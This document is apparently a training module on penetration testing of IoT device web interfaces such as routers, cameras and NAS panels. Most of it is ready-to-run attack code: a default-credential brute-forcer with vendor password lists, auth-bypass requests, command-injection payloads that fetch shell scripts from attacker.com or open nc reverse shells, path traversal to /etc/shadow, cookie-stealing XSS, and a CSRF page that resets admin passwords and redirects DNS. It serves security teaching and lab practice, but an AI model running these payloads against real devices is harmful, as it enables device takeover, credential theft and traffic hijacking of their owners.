# IoT Web Application Security Testing

## Learning Objectives
- Test IoT device web interfaces (admin panels, configuration portals)
- Identify and exploit common IoT web vulnerabilities
- Attack IoT cloud dashboards and management platforms
- Bypass authentication on embedded web servers
- Chain web vulnerabilities for device takeover

## 1. IoT Web Interface Landscape

### 1.1 Types of IoT Web Interfaces
```
IoT Web Attack Surface:
┌─────────────────────────────────────────────────────┐
│                IoT Web Interfaces                    │
├─────────────────────────────────────────────────────┤
│                                                      │
│  1. Device-Embedded Web Servers                      │
│     ├── Router admin panels (192.168.1.1)           │
│     ├── IP camera web UI                            │
│     ├── NAS management interface                    │
│     ├── Printer configuration                       │
│     └── Smart home hub dashboard                    │
│                                                      │
│  2. Cloud Management Platforms                       │
│     ├── Vendor cloud dashboards                     │
│     ├── Fleet management portals                    │
│     ├── OTA update servers                          │
│     └── API management consoles                     │
│                                                      │
│  3. Local Network Services                           │
│     ├── Device discovery pages (SSDP/mDNS)         │
│     ├── Setup wizards (first-run configuration)     │
│     └── Debug/diagnostic interfaces                 │
│                                                      │
│  Common Embedded Web Servers:                        │
│  - lighttpd, nginx (embedded), mini_httpd           │
│  - GoAhead, Boa, thttpd, uhttpd (OpenWrt)          │
│  - Mongoose, ESP8266 WebServer, lwIP httpd          │
└─────────────────────────────────────────────────────┘
```

### 1.2 Reconnaissance
```bash
# Discover IoT web interfaces on network
nmap -sV -p 80,443,8080,8443,8888,4443,9090 192.168.1.0/24

# Identify embedded web server
curl -sI http://192.168.1.1 | grep -i "server"
# Common responses:
# Server: GoAhead-Webs
# Server: lighttpd/1.4.35
# Server: mini_httpd/1.30
# Server: uhttpd
# Server: Boa/0.94.14rc21

# Fingerprint with whatweb
whatweb http://192.168.1.1

# Directory bruteforce (IoT-specific wordlist)
gobuster dir -u http://192.168.1.1 -w /usr/share/seclists/Discovery/Web-Content/IoT-devices.txt

# Common IoT hidden endpoints
for path in /cgi-bin/ /HNAP1/ /goform/ /apply.cgi /config.xml \
  /system.ini /debug /diag /test /backup /firmware /syslog \
  /proc /tmpfs /tmp /etc /var /dev /sys; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "http://192.168.1.1$path")
  echo "$code $path"
done
```

## 2. Authentication Bypass

### 2.1 Default Credentials
```python
#!/usr/bin/env python3
"""Test IoT devices for default credentials"""

import requests
from requests.auth import HTTPBasicAuth, HTTPDigestAuth
import urllib3
urllib3.disable_warnings()

# Comprehensive IoT default credential database
IOT_DEFAULTS = [
    # Routers
    {"vendor": "Generic Router", "users": [
        ("admin", "admin"), ("admin", "password"), ("admin", "1234"),
        ("admin", ""), ("root", "root"), ("root", ""),
        ("user", "user"), ("guest", "guest"),
    ]},
    # IP Cameras
    {"vendor": "Hikvision", "users": [("admin", "12345"), ("admin", "admin123")]},
    {"vendor": "Dahua", "users": [("admin", "admin"), ("888888", "888888")]},
    {"vendor": "Axis", "users": [("root", "pass"), ("root", "root")]},
    {"vendor": "Foscam", "users": [("admin", ""), ("admin", "admin")]},
    # NAS
    {"vendor": "Synology", "users": [("admin", ""), ("admin", "synology")]},
    {"vendor": "QNAP", "users": [("admin", "admin")]},
    # Printers
    {"vendor": "HP Printer", "users": [("admin", ""), ("admin", "admin")]},
    # IoT Hubs
    {"vendor": "Samsung SmartThings", "users": [("admin", "admin")]},
    # Industrial
    {"vendor": "Siemens", "users": [("admin", "admin"), ("user", "user")]},
    {"vendor": "Schneider", "users": [("USER", "USER"), ("ADMIN", "ADMIN")]},
]

class IoTCredentialTester:
    def __init__(self, target):
        self.target = target
        self.session = requests.Session()
        self.found = []

    def test_all(self):
        print(f"[*] Testing default credentials on {self.target}")
        for vendor in IOT_DEFAULTS:
            for username, password in vendor["users"]:
                if self._try_login(username, password):
                    print(f"[+] SUCCESS: {username}:{password} ({vendor['vendor']})")
                    self.found.append((username, password, vendor["vendor"]))

        # Test HTTP Basic/Digest Auth
        self._test_http_auth()
        return self.found

    def _try_login(self, username, password):
        """Try form-based login"""
        login_paths = ["/login", "/cgi-bin/login.cgi", "/userRpm/LoginRpm.htm",
                       "/login.asp", "/login.html", "/goform/login", "/check_user"]
        for path in login_paths:
            try:
                r = self.session.post(
                    f"{self.target}{path}",
                    data={"username": username, "password": password,
                          "user": username, "pass": password},
                    verify=False, timeout=5, allow_redirects=False
                )
                if r.status_code in [200, 302] and "invalid" not in r.text.lower() and "error" not in r.text.lower():
                    return True
            except:
                pass
        return False

    def _test_http_auth(self):
        """Test HTTP Basic and Digest authentication"""
        for vendor in IOT_DEFAULTS:
            for username, password in vendor["users"]:
                try:
                    # Basic Auth
                    r = requests.get(self.target, auth=HTTPBasicAuth(username, password),
                                    verify=False, timeout=5)
                    if r.status_code == 200:
                        print(f"[+] Basic Auth: {username}:{password}")
                        self.found.append((username, password, "HTTP Basic"))
                        return
                    # Digest Auth
                    r = requests.get(self.target, auth=HTTPDigestAuth(username, password),
                                    verify=False, timeout=5)
                    if r.status_code == 200:
                        print(f"[+] Digest Auth: {username}:{password}")
                        self.found.append((username, password, "HTTP Digest"))
                        return
                except:
                    pass

tester = IoTCredentialTester("http://192.168.1.1")
tester.test_all()
```

### 2.2 Authentication Bypass Techniques
```bash
# 1. Direct URL access (skip login page)
curl http://192.168.1.1/config.html
curl http://192.168.1.1/system_status.html
curl http://192.168.1.1/cgi-bin/export_config.cgi

# 2. Cookie manipulation
curl -b "admin=1; loggedin=true; level=15" http://192.168.1.1/admin/

# 3. HTTP header bypass
curl -H "X-Forwarded-For: 127.0.0.1" http://192.168.1.1/admin/
curl -H "Referer: http://192.168.1.1/login.html" http://192.168.1.1/admin/

# 4. HTTP verb tampering
curl -X PUT http://192.168.1.1/admin/config
curl -X OPTIONS http://192.168.1.1/admin/

# 5. Path traversal to bypass auth
curl http://192.168.1.1/..;/admin/
curl http://192.168.1.1/%2e%2e/admin/
curl http://192.168.1.1/login/../admin/config

# 6. HNAP (Home Network Administration Protocol) bypass
# Many D-Link, Cisco, Belkin routers
curl http://192.168.1.1/HNAP1/
curl -X POST http://192.168.1.1/HNAP1/ \
  -H "SOAPAction: http://purenetworks.com/HNAP1/GetDeviceSettings" \
  -d '<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><GetDeviceSettings xmlns="http://purenetworks.com/HNAP1/"></GetDeviceSettings></soap:Body></soap:Envelope>'
```

## 3. Command Injection in IoT Web Interfaces

### 3.1 Common Injection Points
```bash
# IoT devices frequently pass web input directly to shell commands

# Diagnostic/ping pages (most common vulnerability)
# Normal: ping 192.168.1.1
# Injection: 
curl "http://192.168.1.1/cgi-bin/ping.cgi?addr=192.168.1.1;cat+/etc/passwd"
curl "http://192.168.1.1/cgi-bin/ping.cgi?addr=\`id\`"
curl "http://192.168.1.1/cgi-bin/ping.cgi?addr=|ls+-la+/"
curl "http://192.168.1.1/cgi-bin/ping.cgi?addr=192.168.1.1%0als+-la"

# Network configuration
curl -X POST "http://192.168.1.1/cgi-bin/network.cgi" \
  -d "dns1=8.8.8.8;wget+http://attacker.com/shell.sh+-O+/tmp/s;sh+/tmp/s"

# NTP server configuration
curl -X POST "http://192.168.1.1/goform/setSysTime" \
  -d "ntpServer=pool.ntp.org\`nc+attacker.com+4444+-e+/bin/sh\`"

# Hostname/device name (stored command injection)
curl -X POST "http://192.168.1.1/goform/setHostname" \
  -d "hostname=device\$(cat+/etc/shadow>>/tmp/www/shadow.txt)"

# WiFi SSID injection
curl -X POST "http://192.168.1.1/goform/setWifi" \
  -d "ssid=MyNetwork';nc+attacker.com+4444+-e+/bin/sh;'"

# Traceroute/diagnostic tools
curl "http://192.168.1.1/diag?type=traceroute&target=8.8.8.8|cat+/etc/passwd"
```

### 3.2 Automated Command Injection Testing
```python
#!/usr/bin/env python3
"""Automated command injection tester for IoT web interfaces"""

import requests
import urllib3
urllib3.disable_warnings()

class IoTCommandInjector:
    PAYLOADS = [
        # Basic separators
        ";id", "|id", "||id", "&id", "&&id",
        "\nid", "\r\nid", "`id`", "$(id)",
        # Encoded variants
        "%3Bid", "%7Cid", "%0Aid",
        # Bypass filters
        ";i'd'", ";i\"d\"", ";/bin/id",
        ";{id}", ";id\t", "$IFS;id",
        # Time-based detection
        ";sleep 5", "|sleep 5", "$(sleep 5)",
        ";ping -c 5 127.0.0.1", "|ping -c 5 127.0.0.1",
    ]

    def __init__(self, target):
        self.target = target
        self.session = requests.Session()
        self.vulns = []

    def test_endpoint(self, path, method="GET", params=None, data=None):
        """Test an endpoint for command injection"""
        print(f"\n[*] Testing {method} {path}")

        for payload in self.PAYLOADS:
            try:
                if method == "GET" and params:
                    test_params = {k: v + payload for k, v in params.items()}
                    r = self.session.get(f"{self.target}{path}",
                                        params=test_params, verify=False, timeout=10)
                elif method == "POST" and data:
                    test_data = {k: v + payload for k, v in data.items()}
                    r = self.session.post(f"{self.target}{path}",
                                         data=test_data, verify=False, timeout=10)
                else:
                    continue

                # Check for command execution indicators
                indicators = ["uid=", "root:", "bin/sh", "Linux", "BusyBox"]
                for indicator in indicators:
                    if indicator in r.text:
                        print(f"[VULN] Command injection found!")
                        print(f"  Payload: {payload}")
                        print(f"  Response snippet: {r.text[:500]}")
                        self.vulns.append({
                            "path": path, "method": method,
                            "payload": payload, "evidence": r.text[:200]
                        })
                        return True

            except requests.Timeout:
                if "sleep" in payload:
                    print(f"[VULN] Blind command injection (time-based)!")
                    print(f"  Payload: {payload}")
                    self.vulns.append({
                        "path": path, "method": method,
                        "payload": payload, "type": "blind_time"
                    })
                    return True
            except Exception:
                pass

        return False

    def scan_common_endpoints(self):
        """Test common IoT web endpoints"""
        endpoints = [
            ("GET", "/cgi-bin/ping.cgi", {"addr": "127.0.0.1"}, None),
            ("GET", "/diag", {"target": "127.0.0.1"}, None),
            ("POST", "/goform/ping", None, {"pingAddr": "127.0.0.1"}),
            ("POST", "/cgi-bin/network.cgi", None, {"dns": "8.8.8.8"}),
            ("POST", "/goform/setSysTime", None, {"ntpServer": "pool.ntp.org"}),
            ("POST", "/goform/setHostname", None, {"hostname": "device"}),
            ("POST", "/apply.cgi", None, {"action": "ping", "target": "127.0.0.1"}),
        ]
        for method, path, params, data in endpoints:
            self.test_endpoint(path, method, params, data)

        return self.vulns

injector = IoTCommandInjector("http://192.168.1.1")
vulns = injector.scan_common_endpoints()
print(f"\n[*] Found {len(vulns)} vulnerabilities")
```

## 4. Information Disclosure

### 4.1 Configuration File Extraction
```bash
# Many IoT devices expose configuration files
# These contain WiFi passwords, admin credentials, API keys

# Direct config file access
curl http://192.168.1.1/config.xml
curl http://192.168.1.1/system.cfg
curl http://192.168.1.1/backup.tar.gz
curl http://192.168.1.1/export_settings
curl http://192.168.1.1/cgi-bin/export_config.cgi
curl http://192.168.1.1/NETGEAR_router_config.cfg
curl http://192.168.1.1/rom-0  # ZyXEL routers

# Configuration backup endpoints
curl http://192.168.1.1/cgi-bin/config.exp
curl http://192.168.1.1/cgi-bin/backup.cgi
curl "http://192.168.1.1/saveconfig.cgi?export=1"

# Sensitive file access via path traversal
curl "http://192.168.1.1/cgi-bin/view?file=../../../../etc/passwd"
curl "http://192.168.1.1/cgi-bin/view?file=../../../../etc/shadow"
curl "http://192.168.1.1/cgi-bin/view?file=../../../../tmp/config"
curl "http://192.168.1.1/..%2f..%2f..%2f..%2fetc/passwd"

# Debug information endpoints
curl http://192.168.1.1/debug.html
curl http://192.168.1.1/sysinfo
curl http://192.168.1.1/status.cgi
curl http://192.168.1.1/cgi-bin/info.cgi
curl http://192.168.1.1/devinfo
```

### 4.2 Firmware Download from Web Interface
```bash
# Many devices allow firmware download from the web UI
curl http://192.168.1.1/cgi-bin/firmware_download
curl http://192.168.1.1/Firmware/current.bin
curl "http://192.168.1.1/upgrade?action=download"

# Check for firmware update URLs in JavaScript
curl -s http://192.168.1.1/ | grep -oP 'https?://[^"]+firmware[^"]*'
curl -s http://192.168.1.1/ | grep -oP 'https?://[^"]+\.bin[^"]*'
curl -s http://192.168.1.1/ | grep -oP 'https?://[^"]+update[^"]*'
```

## 5. Cross-Site Scripting (XSS) in IoT

### 5.1 Stored XSS on IoT Devices
```bash
# XSS in device name/hostname (persists across sessions)
curl -X POST "http://192.168.1.1/goform/setHostname" \
  -d "hostname=<script>document.location='http://attacker.com/?c='+document.cookie</script>"

# XSS in WiFi SSID (affects all users viewing wireless settings)
curl -X POST "http://192.168.1.1/goform/setWifi" \
  -d "ssid=<img src=x onerror=alert(document.cookie)>"

# XSS in SNMP community string
curl -X POST "http://192.168.1.1/goform/setSNMP" \
  -d "community=<script>fetch('http://attacker.com/'+document.cookie)</script>"

# XSS in log viewer (inject via syslog/network traffic)
# Send crafted syslog message that gets rendered in web UI
echo "<script>alert(1)</script>" | nc -u 192.168.1.1 514

# XSS in UPnP device description
# Modify SSDP response to include XSS in friendlyName
```

## 6. CSRF Attacks on IoT Devices

### 6.1 IoT CSRF Exploitation
```html
<!-- IoT devices rarely implement CSRF protection -->
<!-- Visiting this page changes the admin password -->
<html>
<body onload="document.forms[0].submit()">
<h1>Loading...</h1>
<form method="POST" action="http://192.168.1.1/goform/setPassword" style="display:none">
  <input name="oldPassword" value="">
  <input name="newPassword" value="hacked123">
  <input name="confirmPassword" value="hacked123">
</form>

<!-- Enable remote management -->
<iframe style="display:none" name="f1"></iframe>
<form method="POST" action="http://192.168.1.1/goform/setRemoteMgmt" target="f1">
  <input name="enabled" value="1">
  <input name="port" value="8080">
  <input name="allowAll" value="1">
</form>
<script>setTimeout(function(){document.forms[1].submit()},1000)</script>

<!-- Change DNS settings (redirect all traffic) -->
<iframe style="display:none" name="f2"></iframe>
<form method="POST" action="http://192.168.1.1/goform/setDNS" target="f2">
  <input name="dns1" value="evil.dns.server.com">
  <input name="dns2" value="evil.dns2.server.com">
</form>
<script>setTimeout(function(){document.forms[2].submit()},2000)</script>
</body>
</html>
```

## 7. Hands-On Lab: IoT Web Interface Pentest

### Lab Setup
```bash
# Deploy vulnerable IoT web interfaces
# DVRF (Damn Vulnerable Router Firmware)
git clone https://github.com/praetorian-inc/DVRF.git

# IoTGoat (OWASP IoT testbed)
docker run -d -p 80:80 -p 443:443 iotgoat/iotgoat

# RouterSploit - IoT exploitation framework
pip install routersploit
rsf > use scanners/autopwn
rsf > set target 192.168.1.1
rsf > run
```

### Exercise Checklist
1. Identify and fingerprint the embedded web server
2. Enumerate all accessible endpoints (authenticated & unauthenticated)
3. Test for default credentials using the credential database
4. Attempt authentication bypass (direct URL, cookie, header manipulation)
5. Test all input fields for command injection
6. Search for configuration file disclosure
7. Test for XSS (stored and reflected) in device settings
8. Create CSRF proof-of-concept for password change
9. Extract sensitive data (WiFi creds, API keys, firmware)
10. Document complete attack chain

## Summary
- IoT web interfaces are often the easiest entry point
- Default credentials remain prevalent across IoT devices
- Command injection in diagnostic tools is extremely common
- Configuration files frequently contain plaintext credentials
- CSRF protection is rare in embedded web servers
- Path traversal vulnerabilities expose filesystem contents
- RouterSploit automates many IoT web exploits

---
*Next: [Mobile App Analysis](mobile-app-analysis.md)*
